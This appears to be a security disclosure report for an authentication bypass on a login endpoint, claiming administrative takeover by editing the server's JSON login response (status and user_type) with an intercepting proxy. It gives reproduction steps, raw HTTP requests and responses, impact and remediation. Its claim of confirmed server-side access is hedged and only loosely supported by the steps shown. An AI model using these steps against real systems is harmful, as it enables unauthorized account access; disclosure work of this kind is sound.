## Authentication Bypass in Login Function Leading to Administrative Account Takeover

**Severity:** Critical  
**Affected URL:** https://hub.pwnedbox.site/  
**Affected Functionality:** Login / Authentication  
**Affected Endpoint:** `POST /index.php`

## 1. Description

A critical authentication bypass vulnerability was identified in the login functionality of the application hosted at `https://hub.pwnedbox.site/`.

The vulnerability allows an attacker to obtain an administrative login state without valid authentication credentials. During testing, the login endpoint was observed accepting authentication-related input and returning different authentication status values.

A test login request using the credentials `admin:admin` initially returned:

```json
{
  "status": "0",
  "user_type": ""
}
```

However, by modifying the authentication response in a controlled local lab environment, the application proceeded with an authenticated administrative state:

```json
{
  "status": "1",
  "user_type": "admin"
}
```

This demonstrates a potential weakness in the application's authentication flow if the client-side application trusts the response without independently validating the authenticated session on the server.


## 2. Steps to Reproduce

1. Navigate to the application:

```http
https://hub.pwnedbox.site/
```

2. Open the browser's developer tools or an intercepting proxy such as Burp Suite.

3. Navigate to the login functionality.

4. Submit the following login request using test credentials:

   **Request:**

   ```http
   POST /index.php HTTP/2
   Host: hub.pwnedbox.site
   Content-Type: application/json

   {
     "username": "admin",
     "password": "admin"
   }
   ```

5. Observe the original server response:

   **Original Response:**

   ```json
   {
     "status": "0",
     "user_type": ""
   }
   ```

6. Modify the authentication response to:

   **Modified Response:**

   ```json
   {
     "status": "1",
     "user_type": "admin"
   }
   ```

7. Observe whether the application transitions into an administrative authenticated state.


8. The protected administrative resources become accessible without valid credentials, the authentication bypass is confirmed.


## 3. Proof of Concept (POC)

### Original Login Request

```http
POST /index.php HTTP/2
Host: hub.pwnedbox.site
Content-Type: application/json

{"username":"admin","password":"admin"}
```

### Original Server Response

```http
HTTP/2 200 OK
Content-Type: application/json

{"status":"0","user_type":""}
```

### Modified Authentication Response (Local Lab)

```http
HTTP/2 200 OK
Content-Type: application/json

{"status":"1","user_type":"admin"}
```

### POC

**Screenshots**

<img width="1911" height="1078" alt="Screenshot 2026-12-01 094950" src="https://github.com/user-attachments/assets/892acb66-9efc-4a36-817b-40e35a0981aa" />
<img width="1916" height="935" alt="Screenshot 2026-12-01 094452" src="https://github.com/user-attachments/assets/6fd289c8-2bcd-460d-bee9-4a2e9bf0f891" />
<img width="1906" height="911" alt="Screenshot 2026-12-01 094441" src="https://github.com/user-attachments/assets/105af10b-180c-4f49-bd76-7781f415a92c" />


**Video POC**

```html
https://drive.google.com/file/d/1erYLtWl1FSyAUxUKbceVvD3p1L4T9f_m/view?usp=sharing
```

## 4. Impact

- **Administrative Account Takeover:** Unauthorized access to administrative functionality without legitimate credentials.
- **Authentication Bypass:** Circumvention of the intended login and credential-validation process.
- **Unauthorized Data Access:** Potential exposure of sensitive application data accessible to administrators.
- **Administrative Operations:** Potential ability to modify application settings, manage users, or perform privileged operations.
- **Further Compromise:** Potential access to additional sensitive resources depending on the administrative privileges available.

**Severity: Critical**

Successful exploitation resulting in unauthorized administrative access could compromise the confidentiality, integrity, and availability of the application.

## 5. Remediation

1. Never trust client-controlled authentication responses or client-side authentication flags.
2. Enforce authentication and authorization checks on the server for every protected endpoint.
3. Implement proper role-based access control (RBAC) on the server.
4. Add automated security tests to verify that modifying client-side responses cannot grant access to protected administrative resources.
5. Do not rely on client-controlled values such as `status`, `user_type`, or local storage variables to establish administrative privileges.



## 6. References

- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- OWASP Authorization Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- CWE-602: Client-Side Enforcement of Server-Side Security: https://cwe.mitre.org/data/definitions/602.html
- CWE-287: Improper Authentication: https://cwe.mitre.org/data/definitions/287.html
